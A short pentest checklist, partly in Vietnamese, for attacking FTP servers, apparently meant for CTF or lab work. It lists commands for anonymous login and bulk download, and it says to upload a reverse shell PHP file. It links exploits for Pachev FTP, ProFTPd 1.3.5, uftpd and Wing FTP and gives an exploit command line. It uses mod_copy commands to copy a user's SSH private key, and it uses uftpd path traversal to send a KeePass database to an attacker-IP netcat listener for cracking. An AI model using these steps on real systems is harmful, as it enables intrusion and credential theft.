- [ ] `ftp <Target-IP> <Port>`
	kiểm tra anonymous nếu có
- [ ] `ls -al`
- [ ] `prompt`
- [ ] `mget*`
- [ ] xem folder nào có index.php, nếu cho upload được thì tải revershell.php lên
- Pachev FTP Server 1.0
	- [ ] https://www.exploit-db.com/exploits/47956
	- [ ] https://github.com/pachev/pachev_ftp
	- [ ] /export/samba/secure/smbpasswd.bak
	- [ ] /etc/samba/smb.conf
- ProFTPd 1.3.5
	- [ ] https://github.com/t0kx/exploit-CVE-2015-3306
	- [ ] `python3 ./exploit.py --host <Target-IP> --port <Port> --path "/var/www/html/"`
	- [ ] https://www.exploit-db.com/exploits/36803
	- [ ] `nc <Target-IP> 21` 
	- [ ] `cpfr /home/tyken/.ssh/id_rsa`
	- [ ] `cpto /var/tmp/id_rsa`
- uftpd FTP server versions 2.7 to 2.10
	- [ ] `CVE-2020-20277`
	- [ ] `sudo nc -lvnp 9001 > file.kdbx`
	- [ ] `nc <Target-IP> 21`
		`USER <User>`
		`PASS <Pasword>`
		`PORT 192,168,xx,xx,35,41`
		`RETR ../../../opt/file.kdbx
	- [ ] `Port = ( 35 × 256 ) + 41 = 8960 + 41 = 9001` 
		`192,168,xx,xx - <Attcker-IP>`
	- [ ] `carck file.kdbx`
- Wing FTP Server 4.3.8 - Authenticated Remote Code Execution (RCE)
	- [ ] https://www.exploit-db.com/exploits/50720
	- [ ] 